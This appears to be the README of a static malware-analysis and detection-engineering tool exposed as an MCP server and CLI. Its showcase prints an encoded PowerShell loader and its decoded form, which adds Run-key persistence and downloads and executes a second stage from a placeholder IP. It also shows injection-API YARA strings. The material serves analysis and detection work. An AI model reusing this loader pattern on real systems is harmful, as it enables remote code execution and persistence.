<div align="center">

# MAA: Malware Analysis Anything

### REA-powered, code-first malware analysis & detection-engineering MCP & CLI.

**Built on top of [`morluto/rea`](https://github.com/morluto/rea) (`rea-agents`) for deep reverse engineering (IDA Pro, Ghidra, Hopper, Rizin, Electron/JS, .NET, APK), adding mandatory code-chain verification (`CODE_VERIFIED` vs. `SURFACE_TRIAGE_ONLY`), multi-layer script deobfuscation, IOC extraction, MITRE ATT&CK mapping, YARA/Sigma generation, and `EvidenceLedger` anti-hallucination lineage.**

[![GitHub stars](https://img.shields.io/github/stars/zany4r/maa?style=flat-square&logo=github)](https://github.com/zany4r/maa/stargazers)
[![MIT license](https://img.shields.io/badge/license-MIT-f4c430?style=flat-square)](LICENSE)
[![Node.js](https://img.shields.io/badge/node-%3E%3D20.0.0-339933?style=flat-square&logo=node.js&logoColor=white)](https://nodejs.org/)
[![MCP Server](https://img.shields.io/badge/MCP-22%20Tools-7c3aed?style=flat-square)](mcp.json)
[![Supported platforms: macOS, Windows, and Linux](https://img.shields.io/badge/macOS%20%7C%20Windows%20%7C%20Linux-4493F8?style=flat-square)](#quick-start)

[Quick Start](#quick-start) · [Before and After](#before-and-after) · [Code-First & No-Blind-Verdict](#code-first-verification-code_verified-vs-surface_triage_only) · [Evidence Lineage](#how-evidence-lineage-prevents-agent-hallucination) · [MCP Tools](#mcp-tools-and-cli) · [Showcases](#reproducible-showcases)

```bash
npx -y malware-analysis-anything setup
```

</div>

<div align="center">
  <img src="docs/assets/demo.gif" alt="MAA terminal demo: PE triage, PowerShell deobfuscation, YARA and Sigma generation" width="900" />
</div>

> [!IMPORTANT]
> **MAA is strictly static & code-first.** It never executes target binaries, scripts, or macros.
> For compiled binaries and packaged apps, MAA delegates deep reverse engineering to **`morluto/rea` (`rea-agents`)** (IDA Pro, Ghidra, Hopper, Rizin, Electron/JS, .NET, APK) and refuses to emit a blind `MALICIOUS` verdict from shallow PE/ELF headers alone (`SURFACE_TRIAGE_ONLY` cap until actual code is verified via `CODE_VERIFIED`).
> Core PE32/PE32+/ELF/Mach-O pre-filtering, Shannon entropy, multi-layer script deobfuscation, IOC extraction, MITRE ATT&CK mapping, YARA scanning/generation, and Sigma generation run in pure TypeScript with **zero external dependencies**.

---

## Before and After

Feed an unreadable, multi-layer payload or suspicious binary in; get decoded Stage-2 logic, verified code chains, defanged IOCs, YARA, and valid Sigma YAML out. Every output below is unedited CLI output from [`showcases/`](showcases/README.md).

### 1. Multi-layer PowerShell deobfuscation (`maa deobf`)

**Input** ([`showcases/case1-powershell-loader/payload.ps1`](showcases/case1-powershell-loader/payload.ps1)):

```powershell
powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand JAByAGEAdwAgAD0AIABbAFMAeQBzAHQAZQBtAC4AQwBvAG4AdgBlAHIAdABdADoAOgBGAHIAbwBtAEIAYQBzAGUANgA0AFMAdAByAGkAbgBnACgAJwBIADQAcwBJAEEAQQBBAEEAQQBBAEEAQQBDAG0AMgBTAFQAMgB2AGoATQBCAEQARgA3AC8ANABVAFEAOQBiAGcAQgBGAGIASwBIADkASwB5AG0ANQBLAEQAUwBYAGQAcABLAFUAbABEAG4AVABRAFgAdwA2AEoASQBZADEAdABiAFIAVABMAFMATwBFADcASwBmAHYAagBGAGEAUQBzADkAOQBEADcAdgAvAGQANwBNAG0AMgArAFEAaQBRAEkAaABuAEMAMQBWAFMARgBwAEMAUgBxAEoARQBOAGcASABqAGgARQBJAFAAaABUADUAUgA0AHgARQBLADUAMgBHAFoAcABoAEEAcQAxADAAbwBSAEUAUABvAEsAQwAyAEYATABWAEkATQBvAGwAcABPAHQATgB6AEMASABwAEMASwBxAFoAOABQAGgAKwBPAGMAUABmAGoAWABtADQAOQBHAEkAVAB5AGYARAAwAEQAbABPAGUAQgAzAEcAUwBSAFQAdgBVAFUAaABuAFAAOAAzAEsAQwBjAGUAVABPAE4AUQBHAHUAYgBaAEgAWQBiAFEAYQB5AGcAcgBsAGkANwBaAEoARgBOAGYAbwBnAHcANgAwAEYAbABUAEIASABIAG8AeAAyAHUATQBzAFgAYQA5AHYAMAAwADIAYQBMADcAWAAwAEwAcgBpAEMAOABwADIAMgB5AHIAVQBoAEQAMABkAFoAdQBVAEIALwBtAGwAbwBKAHcAZwA3AFkAaQAyAEsAUAA1AFEATwBlAE8AKwBEAGQAdwAyAEkANwB5AHoATgBYAFUAQwBzADgAZgBxAEYAZgBOAE4ANgBqAHAAZQBjAE8ANgBtAHoAKwAxAE4AZwBrAFcAbQBIAEwANwBnAGsAUABhACsAOQBxADkASABRAEcAZABnAG4AegBZAGMAdABXADQAbwBDAFEAdgBEAHQAcwBMACsARABzAEsAQgBOAGcAegA4AEkAMABDAEwAMwBhAHQAZQBoAEQAaABjAFkAQQBhADYASABTAFMAcQBFAEYAVgBtAGkARAA4AEgAbQA3AEgAcgBBAFAAdwB1AFoAYwBJADIAVABrAHQAUwAyAEIALwBYAFoAZQBJAHYAeQBEAHgANABiAFkAcQBqAEUAbQBpAGwAcwBKAGMAKwBoAFMAUABlADcALwBvAGkAVABJAHoAbwBIAHcAdwBGAGQASQBmAEkAZgA3AGgAZABGAG8AcQBaAHYAaQBkADkAZwBWAEcASABpAHEAVgBEAC8AWgBCAHYAUQBzAEwAZABGAFMAOABoADIAUwBwAFgAdgBWAHgAbwBqAGgARgBSADkAQgAvAHoAMAA3AHIARABZAHcASAB2AEgAUgBEAGUAeQAwAHYAWgA3AGUAdwBPAGwANgBPAGsAZwBHAFUAYQB3AEUAQwBaAGgARABaADMAbgByAFcAdAB2ADkAeABWAHUANgAvAGwAdgB2AGcAKwBqAGUASAB0ADAATABzAGwAKwBuADIAbQBQAG8AVABnAGMAWAAwAFgAOQBiAFYAMgBvAHQAVwB3AEkAQQBBAEEAPQA9ACcAKQA7ACAA...
```

**Output** (`npx -y malware-analysis-anything deobf showcases/case1-powershell-loader/payload.ps1`):

```text
Malware Analysis Anything (maa) v1.0.3
REA-powered, code-first malware auditing, deobfuscation, YARA/Sigma & MITRE ATT&CK.

Language:       powershell
Layers Decoded: 2
Extracted URLs: http://198.51.100.42/stage2.ps1, http://c2.example.invalid/checkin

Deobfuscated Output:
$raw = # Safe synthetic Stage-2 loader fixture for MAA showcase (defanged)
$c2Url = 'http://198.51.100.42/stage2.ps1'
$beacon = 'http://c2.example.invalid/checkin'
$persistPath = "$env:APPDATA\Microsoft\Windows\svchost_update.ps1"
$regKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
New-ItemProperty -Path $regKey -Name 'WindowsUpdateSvc' -Value "powershell -w hidden -file $persistPath" -PropertyType String -Force | Out-Null
$wc = New-Object System.Net.WebClient
$wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)')
$data = $wc.DownloadString($c2Url)
Invoke-Expression $data; $ms = New-Object IO.MemoryStream(,$raw); $gs = New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress); $sr = New-Object IO.StreamReader($gs); IEX ($sr.ReadToEnd())
```

### 2. Surface PE32+ triage (`maa triage`) vs. REA code-verified audit (`maa audit`)

Running fast static surface triage alone (`npx -y malware-analysis-anything triage showcases/case3-synthetic-pe/synthetic_loader.bin`) intentionally caps the verdict at **`SURFACE_TRIAGE_ONLY`** (`39/100`, `SUSPICIOUS`) because no decompiled function code has been inspected yet:

```text
Sample:         synthetic_loader.bin (pe32+)
SHA-256:        a99a1dae821127e6e0421c9817fb998475a995322e55f95c583e9d4316cc3bcf
Size / Entropy: 3584 bytes / 1.3898 bits
Verdict:        SUSPICIOUS (39/100, MEDIUM)
Family:         Loader/Dropper
Counts:         IOCs=6 | AntiAnalysis=2 | YARA=1 | MITRE=4

YARA Matches:
  • RAT_Process_Injection_APIs [rat, injection]

MITRE ATT&CK:
  • T1055 Process Injection (Defense Evasion)
  • T1547 Boot or Logon Autostart Execution (Persistence)
  • T1497 Virtualization/Sandbox Evasion (Defense Evasion)
  • T1622 IsDebuggerPresent API (Defense Evasion)

Summary: Sample "synthetic_loader.bin" (pe32+) scored 39/100 (MEDIUM, verdict: suspicious, mode: SURFACE_TRIAGE_ONLY, classification: Loader/Dropper).
```

To confirm malicious behavior on a compiled binary, run **`maa audit <file>`** (or the `deep_malware_audit` MCP tool), which drives **REA** (`rea-agents`) to inspect procedures and decompile suspicious functions, verifies multi-step code chains (`process_injection`, `ransomware_encryption`, `infostealer_exfil`, `c2_beacon_dispatch`, `persistence_evasion`), and elevates the verdict to **`CODE_VERIFIED`**.

**Generated YARA** (`maa yara showcases/case3-synthetic-pe/synthetic_loader.bin --generate`):

```yara
rule MAA_synthetic_loader_bin {
  meta:
    description = "Auto-generated YARA rule by Malware Analysis Anything"
    author = "Malware Analysis Anything (MAA)"
    severity = "medium"
    sha256 = "a99a1dae821127e6e0421c9817fb998475a995322e55f95c583e9d4316cc3bcf"
    md5 = "1d7a2d6c9ffa8955e5a54e5ccdb47438"
  strings:
    $s1 = "`.rdata" ascii wide
    $s2 = "@.idata" ascii wide
    $s3 = "http://192.0.2.99/gate.php" ascii wide
    $s4 = "http://telemetry.example.invalid/v1/report" ascii wide
    $s5 = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" ascii wide
    $s6 = "Global\\SyntheticLoaderShowcase_01" ascii wide
    $s7 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" ascii wide
    $s8 = "SeDebugPrivilege" ascii wide
    $s9 = "KERNEL32.dll" ascii wide
    $s10 = "VirtualAlloc" ascii wide
    $s11 = "WriteProcessMemory" ascii wide
  condition:
    2 of ($s*)
}
```

**Generated Sigma** (`maa sigma showcases/case3-synthetic-pe/synthetic_loader.bin`):

```yaml
title: 'MAA - synthetic_loader.bin - Suspicious Network Indicators'
id: 9d10ca7b-307c-4ecf-9f95-60acfe932355
status: experimental
description: Detects outbound network connections or DNS queries to observed malware IOCs.
author: Malware Analysis Anything (MAA)
logsource:
  category: network_connection
  product: windows
detection:
  selection_ip:
    DestinationIp:
      - '192.0.2.99'
  condition: selection_ip
falsepositives:
  - Legitimate administrative or developer traffic to shared cloud endpoints
level: high
tags:
  - attack.defense_evasion
  - attack.persistence
  - attack.t1055
  - attack.t1547
  - attack.t1497
  - attack.t1622
```

---

## Quick Start

### 1. One-command MCP setup (recommended)

Auto-detects installed MCP clients (**Claude Desktop**, **Claude Code**, **Cursor**, **Antigravity**, **Windsurf**, **VS Code**), previews the exact unified config diff, backs up existing configs to `<path>.bak.<timestamp>`, and registers `maa`:

```bash
npx -y malware-analysis-anything setup
```

Useful `setup` flags:

```bash
# Preview config changes without modifying any files
npx -y malware-analysis-anything setup --dry-run

# Apply non-interactively to a specific client
npx -y malware-analysis-anything setup --client cursor --yes

# Register a local build (node dist/mcp/server.js) instead of npx
npx -y malware-analysis-anything setup --local
```

Or run the stdio MCP server directly:

```bash
npx -y malware-analysis-anything mcp
```

### 2. Run from source

```bash
git clone https://github.com/zany4r/maa.git
cd maa
npm install
npm run build
node dist/cli/index.js --help
```

### 3. CLI workflows

```bash
# Check REA status, active RE providers (IDA Pro, Ghidra, Hopper, Rizin, JS), and local tools
npx -y malware-analysis-anything engines

# REA-first deep code audit (decompile via REA -> verify code chains -> CODE_VERIFIED verdict + YARA/Sigma)
npx -y malware-analysis-anything audit ./sample.exe --provider ghidra --max-decompile 5

# Fast static surface triage (PE/ELF/Mach-O, IOCs, YARA, MITRE; capped at SURFACE_TRIAGE_ONLY for compiled binaries)
npx -y malware-analysis-anything triage ./sample.exe --out ./triage.json --json

# Multi-layer script deobfuscation (PowerShell, Batch, JS, VBA)
npx -y malware-analysis-anything deobf ./payload.ps1

# Audit Ghidra/IDA/JADX decompiled code for multi-step malicious code chains
npx -y malware-analysis-anything analyze-code ./decompiled.c --lang c

# Extract Network, Host, and Crypto IOCs
npx -y malware-analysis-anything iocs ./sample.exe --json

# Scan with built-in/custom YARA rules, or auto-generate YARA / Sigma rules
npx -y malware-analysis-anything yara ./sample.exe --rules ./custom.yar
npx -y malware-analysis-anything yara ./sample.exe --generate --out ./rule.yar
npx -y malware-analysis-anything sigma ./sample.exe --out ./rule.yml

# Generate a full Observed / Inferred / Unknown Markdown analyst report
npx -y malware-analysis-anything report ./sample.exe --out ./report.md
```

---

## Code-First Verification (`CODE_VERIFIED` vs. `SURFACE_TRIAGE_ONLY`)

Most static triage tools cry wolf on legitimate dual-use software because they see an isolated API import like `VirtualAlloc` or `InternetOpenA`. MAA enforces a **No-Blind-Verdict** policy in [`verdictEngine.ts`](src/analysis/verdictEngine.ts) and [`codeAnalyzer.ts`](src/analysis/codeAnalyzer.ts):

1. **`SURFACE_TRIAGE_ONLY` (Capped at `<= 39/100`, `suspicious`)**: Any compiled binary (`PE32`, `PE32+`, `ELF`, `Mach-O`) evaluated without decompiled code inspection is **never** labeled `malicious` or `likely_malicious`. MAA records an explicit `No-Blind-Verdict` gap in `unknownGaps` and recommends `maa audit <file>`.
2. **`CODE_VERIFIED`**: Achieved when **REA** (`rea-agents`) decompiles procedures/apps (or when script deobfuscation inspects decoded script layers) and MAA verifies **multi-step malicious code chains**:
   - `CHAIN-001` (`process_injection`): Remote allocation + write + remote thread/APC execution (`T1055`).
   - `CHAIN-002` (`ransomware_encryption`): File enumeration/traversal + symmetric encryption + recovery inhibition (`T1486`).
   - `CHAIN-003` (`infostealer_exfil`): Browser/credential store access + decryption/collection + outbound exfiltration (`T1003` / `T1041`).
   - `CHAIN-004` (`c2_beacon_dispatch`): Network C2 communication + command dispatch/execution loop (`T1071`).
   - `CHAIN-005` (`persistence_evasion`): Anti-analysis/AMSI/ETW evasion + persistence installation (`T1547` / `T1562`).

| What MAA Does | What MAA Does Not Do |
| :--- | :--- |
| Delegates deep RE of native, Electron/JS, `.NET`, and APK targets to **`morluto/rea`** (`rea-agents`: IDA Pro, Ghidra, Hopper, Rizin, etc.) via safe `execFile` argument arrays. | Does **not** execute samples, emulate CPU instructions, or detonate binaries in a dynamic sandbox. |
| Requires multi-step code-chain verification (`CODE_VERIFIED`) before confirming compiled binaries as malicious, capping header-only triage at `SURFACE_TRIAGE_ONLY`. | Does **not** unpack custom native packers (Themida, VMProtect, custom crypters) at runtime—flags high-entropy/anomalous sections as an `Unknown` coverage gap. |
| Unwraps common script obfuscation layers (PowerShell `-EncodedCommand`/Gzip/UTF-16LE, Batch `SET` chains, JS `Buffer.from`/`String.fromCharCode`, VBA) iteratively. | Does **not** replace human reverse engineers for complex custom protocol reversing or kernel-mode rootkit analysis. |
| Anchors every claim (including ingested REA Evidence v2 records) to an `EvidenceLedger` with `Observed`, `Inferred`, and `Unknown` tiers. | Does **not** guarantee zero false positives on dual-use admin tools; treat generated YARA/Sigma as triage starting points before production deployment. |

---

## How Evidence Lineage Prevents Agent Hallucination

When an LLM triages a binary, the failure mode is **confabulation**: citing an API it didn't see, claiming a sample is "ransomware" without pointing to the encryption loop, or hiding what it failed to inspect (such as a high-entropy packed section).

MAA enforces structural separation in [`EvidenceLedger`](src/evidence/ledger.ts):

1. **Session & Root Evidence (`smp_...` / `ev_...`)**: `open_sample` hashes the file (`SHA-256`, `SHA-1`, `MD5`, size, Shannon entropy) and writes a root `file` evidence record with `parent_evidence_id: null`.
2. **REA Evidence v2 Ingestion**: `EvidenceLedger.ingestReaEvidence(...)` ingests REA's `{ evidence_id, normalized_result, raw_result, analysis_profile }` payloads into `Observed` / `Inferred` / `Unknown` records while preserving `parent_evidence_id` lineage.
3. **Three Epistemic Tiers**:
   - **`Observed`**: Deterministic bytes, hashes, section tables, import names, exact regex/YARA matches, decompiled function bodies from REA, and decoded strings directly present in the sample.
   - **`Inferred`**: Behavioral classifications, multi-step code chains, threat scores (`0–100`), family labels, and MITRE ATT&CK technique mappings derived from `Observed` records.
   - **`Unknown`**: Explicit coverage gaps—for example, `No-Blind-Verdict` when REA/decompilation is unavailable, high-entropy/packed sections (`> 7.0` bits/byte), or runtime-only C2 resolution.

Agents can inspect any step of the chain at any time via `get_evidence` (`evidence_id` or `sample_id`).

---

## MCP Tools and CLI

MAA exposes **22 MCP tools** over stdio (defined in [`src/mcp/server.ts`](src/mcp/server.ts) and [`mcp.json`](mcp.json)):

| MCP Tool | CLI Equivalent | Purpose |
| :--- | :--- | :--- |
| `deep_malware_audit` | `maa audit <file>` | **Recommended**: REA-first deep audit (decompile via REA -> code-chain verification -> `CODE_VERIFIED` verdict, IOCs, YARA, Sigma). |
| `rea_list_procedures` | — | List functions/procedures in a binary via REA (`rea-agents`). |
| `rea_decompile_function` | — | Decompile a specific procedure/address via REA (IDA Pro, Ghidra, Hopper, Rizin). |
| `rea_trace_xrefs` | — | Trace cross-references to/from an address or symbol via REA. |
| `rea_inspect_app` | — | Inspect Electron/JavaScript apps, `.NET` assemblies, or packaged artifacts via REA. |
| `maa_engines_status` | `maa engines` | Discover live REA status, active RE providers, and local static tools. |
| `open_sample` | — | Open a sample session (`smp_...`), compute SHA-256/SHA-1/MD5 and entropy, and detect format. |
| `close_sample` | — | Close an active sample session and release retained memory. |
| `triage_sample` | `maa triage <file>` | Fast static surface triage (capped at `SURFACE_TRIAGE_ONLY` for compiled binaries without code verification). |
| `analyze_pe_elf` | `maa triage <file>` | Deep PE32/PE32+ (sections, imphash, IAT/EAT, TLS, `.rsrc`, overlay) or ELF/Mach-O hardening analysis. |
| `extract_iocs` | `maa iocs <file>` | Extract Network (IP/URL/domain/`.onion`/webhooks), Host (registry/mutex/services), and Crypto IOCs. |
| `detect_anti_analysis` | `maa scan <file>` | Detect anti-debug, anti-VM, anti-sandbox, timing, direct syscall, and AMSI/ETW bypass patterns. |
| `scan_yara` | `maa yara <file>` | Scan binaries, scripts, or text against built-in malware rules or `--rules <path>`. |
| `generate_yara` | `maa yara <file> --generate` | Auto-generate a YARA rule from a sample's unique strings, hashes, and magic bytes. |
| `generate_sigma` | `maa sigma <file>` | Auto-generate Sigma YAML behavioral detection rules from extracted IOCs and MITRE ATT&CK tags. |
| `deobfuscate_script` | `maa deobf <file>` | Iteratively decode PowerShell, Batch, JavaScript/Node.js, and VBA macro obfuscation layers. |
| `analyze_decompiled_code` | `maa analyze-code <file>` | Hunt for multi-step malicious code chains inside Ghidra/IDA/JADX/Rizin decompiled code. |
| `map_mitre_attack` | `maa mitre <file>` | Map observed APIs, behaviors, and IOCs to MITRE ATT&CK tactics/techniques and malware family. |
| `inspect_archive_malware` | `maa scan <file>` | Inventory ZIP, APK, JAR, Electron ASAR, PyInstaller CArchive, OLE2, and `.pyc` headers. |
| `hunt_shellcode` | `maa scan <file>` | Scan raw buffers or binaries for x86/x64 NOP sleds, PEB/TEB walking, egg-hunters, and syscall stubs. |
| `generate_malware_report` | `maa report <file>` | Generate a complete `Observed` / `Inferred` / `Unknown` Markdown or JSON malware analysis report. |
| `get_evidence` | — | Retrieve retained `EvidenceLedger` records and `parent_evidence_id` lineage. |

---

## Reproducible Showcases

All three fixtures in [`showcases/`](showcases/README.md) are safe, defanged, synthetic samples using RFC-5737 TEST-NET IPs and RFC-2606 `.invalid` domains:

- **Case 1 — Multi-layer PowerShell loader** ([`showcases/case1-powershell-loader/`](showcases/case1-powershell-loader/)): UTF-16LE `-EncodedCommand` wrapping a Gzip-compressed `FromBase64String` Stage-2 downloader (`Layers Decoded: 2`, extracted C2 URLs, YARA, Sigma).
- **Case 2 — Electron/Node stealer script** ([`showcases/case2-electron-stealer/`](showcases/case2-electron-stealer/)): Base64 `Buffer.from` + `String.fromCharCode` obfuscation, browser/Discord/SSH/AWS credential path targeting, and `HKCU\...\Run` persistence.
- **Case 3 — Synthetic PE32+ loader** ([`showcases/case3-synthetic-pe/`](showcases/case3-synthetic-pe/)): Valid AMD64 PE with `.text`/`.rdata`/`.idata`, `VirtualAlloc`/`WriteProcessMemory`/`CreateRemoteThread`/`IsDebuggerPresent` imports, `39/100 SUSPICIOUS (SURFACE_TRIAGE_ONLY)` under shallow triage (`maa triage`), `RAT_Process_Injection_APIs` YARA hit, and valid multi-document Sigma YAML.

---

## Supported Engines

- **[`morluto/rea`](https://github.com/morluto/rea) (`rea-agents`)** *(Primary Deep RE Layer)*: Auto-discovered via `MAA_REA_BIN`, `rea` on `PATH`, or `npx -y rea-agents@latest` (requires Node.js `^22.23.4 || ^24.22.1 || >=26.12.1`). Powers IDA Pro, Ghidra, Hopper, Rizin, Electron/JS, `.NET`, and APK inspection.
- **Built-in TypeScript Engine** *(Always Ready)*: Zero-dependency PE/ELF/Mach-O pre-filter, entropy & packer detector, string extractor, archive/shellcode scanner, multi-layer script deobfuscator, multi-step code-chain analyzer, IOC extractor, MITRE mapper, YARA scanner/generator, and Sigma generator.
- **Ghidra Headless / IDA Pro / JADX / Rizin / radare2 / YARA / FLOSS / `diec`** *(Optional)*: Auto-discovered when available locally.

---

## Client Integration and Safety

- **Bundled manifests**: [`mcp.json`](mcp.json), [`.claude-plugin/plugin.json`](.claude-plugin/plugin.json), [`.cursor-plugin/plugin.json`](.cursor-plugin/plugin.json), and [`skills/malware-analysis-anything/SKILL.md`](skills/malware-analysis-anything/SKILL.md).
- **Safety**: MAA is strictly static & code-first, but always handle live malware inside an isolated VM or air-gapped lab. See [`DISCLAIMER.md`](DISCLAIMER.md) and [`SECURITY.md`](SECURITY.md).

## License & Docs

- [MIT License](LICENSE)
- [Contributing Guide](CONTRIBUTING.md)
- [Security Policy](SECURITY.md)
- [Disclaimer](DISCLAIMER.md)
